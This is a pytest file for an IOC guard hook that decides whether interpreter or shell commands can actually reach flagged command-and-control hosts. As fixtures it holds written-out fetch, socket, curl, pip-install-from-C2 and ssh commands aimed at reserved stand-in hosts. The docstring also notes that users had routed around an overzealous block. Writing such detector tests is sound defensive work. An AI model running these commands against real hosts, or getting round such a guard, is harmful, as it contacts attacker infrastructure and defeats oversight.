#!/usr/bin/env python3
"""
Interpreter code that never touches the network is a MENTION on the general IOC path (0.1.10).

WHY: 0.1.7 taught the model-download check that `python3 - <<EOF` code which only edits text
cannot fetch anything. The general IOC path never got the rule: on 2026-12-16, during the
TunnelVX ingest, every python heredoc that wrote a doc or memory note naming a C2 domain was
BLOCKED as if it had contacted it. Workaround was to stop using Bash for those edits — a guard
people route around is a guard that is off.

Fixtures are RFC 5737 / RFC 6761 reserved values. No DB, no network.
"""
import importlib.util
import os

import pytest

spec = importlib.util.spec_from_file_location(
    "guard", os.path.join(os.path.dirname(__file__), "..", "plugin", "scripts", "nullcone-guard.py")
)
guard = importlib.util.module_from_spec(spec)
spec.loader.exec_module(guard)

IP = "203.0.113.99"
DOM = "c2.example"
URL = f"wss://{DOM}/api/streams/v1/data"
VALUES = {IP, DOM, URL}


def reach(command):
    return guard._reaching_values(guard._strip_data_heredocs(command), VALUES)


MENTIONS = [
    (f"python3 - <<'EOF'\np = 'notes.md'\ns = open(p).read()\n"
     f"s = s.replace('TODO', 'C2 {DOM} rotated')\nopen(p, 'w').write(s)\nEOF",
     "the shape that blocked on 2026-12-16: a heredoc editing a note"),
    (f"python3 - <<'EOF'\nrows = ['{URL}', '{IP}']\nprint('\\n'.join(rows))\nEOF",
     "heredoc that only prints"),
    (f"python3 -c \"print('{DOM}')\"", "-c code that only prints"),
    (f"python3 -c \"import json; json.dump(['{IP}'], open('x.json','w'))\"", "-c writes a file"),
    (f"node -e \"console.log('{URL}')\"", "node -e that only logs"),
    (f"ssh rising docker exec -i c python3 - <<'EOF'\nprint('{DOM}')\nEOF",
     "remote interpreter reading inert code on stdin"),
    (f"cd /x && python3 - <<'EOF'\nopen('m.md','a').write('`{DOM}` seen\\n')\nEOF",
     "markdown backticks in the text are not shell execution"),
]

REACHES = [
    (f"python3 - <<'EOF'\nimport urllib.request\nurllib.request.urlopen('http://{IP}/')\nEOF",
     "heredoc that fetches"),
    (f"python3 - <<'EOF'\nfrom socket import create_connection\ncreate_connection(('{IP}', 443))\nEOF",
     "aliased socket import"),
    (f"python3 - <<'EOF'\nimport subprocess\nsubprocess.run(['curl', '{URL}'])\nEOF",
     "shelling out"),
    (f"python3 -c \"import requests; requests.get('https://{DOM}/')\"", "-c that fetches"),
    (f"python3 -c \"__import__('urllib.request').request.urlopen('http://{IP}')\"",
     "dynamic import"),
    (f"python3 -c \"exec(open('s.py').read()); go('{DOM}')\"", "exec of unknown code"),
    (f"node -e \"require('https').get('https://{DOM}/')\"", "node https module"),
    (f"node -e \"fetch('{URL}')\"", "node fetch"),
    (f"python3 -c \"print('{DOM}')\" && curl https://{DOM}/", "a fetch after inert code"),
    (f"python3 -c \"print('$(curl -s http://{IP})')\"", "command substitution runs in the shell"),
    (f"ssh root@{IP} python3 - <<'EOF'\nprint(1)\nEOF", "the ssh destination is still reached"),
    (f"python3 script.py {DOM}", "a script file is unseen code: fail closed"),
    (f"python3 -m pip install https://{DOM}/pkg.tar.gz", "-m is not inert code"),
    (f"bash <<'EOF'\ncurl https://{DOM}/\nEOF", "heredoc to a shell is commands"),
    (f"ssh rising docker exec -i c bash - <<'EOF'\ncurl {IP}\nEOF", "remote shell on stdin"),
]


@pytest.mark.parametrize("command,why", MENTIONS, ids=[w for _, w in MENTIONS])
def test_inert_interpreter_code_is_a_mention(command, why):
    assert not reach(command), why


@pytest.mark.parametrize("command,why", REACHES, ids=[w for _, w in REACHES])
def test_code_that_can_reach_still_blocks(command, why):
    assert reach(command), why


def _hit(value):
    return {"value": value, "severity": 9, "confidence": 95, "confidence_score": 0.51,
            "confidence_tier": "community", "blockable": True, "family": "t",
            "ioc_type": "domain", "tags": []}


def test_handle_bash_warns_on_note_writing_heredoc(monkeypatch, capsys):
    monkeypatch.setattr(guard, "_check_all", lambda ind: [_hit(DOM)])
    monkeypatch.setattr(guard, "_lookup", lambda v: None)
    guard.handle_bash({"command": MENTIONS[0][0]})          # must not SystemExit
    assert "BLOCK" not in capsys.readouterr().out


def test_handle_bash_blocks_fetching_heredoc(monkeypatch):
    monkeypatch.setattr(guard, "_check_all", lambda ind: [_hit(IP)])
    monkeypatch.setattr(guard, "_lookup", lambda v: None)
    with pytest.raises(SystemExit):
        guard.handle_bash({"command": REACHES[0][0]})


def test_mcp_code_field_uses_the_same_rule(monkeypatch, capsys):
    monkeypatch.setattr(guard, "_lookup", lambda v: _hit(v) if v == DOM else None)
    guard.handle_mcp("mcp__runner__exec", {"code": f"print('{DOM}')", "language": "python"})
    assert "BLOCK" not in capsys.readouterr().out
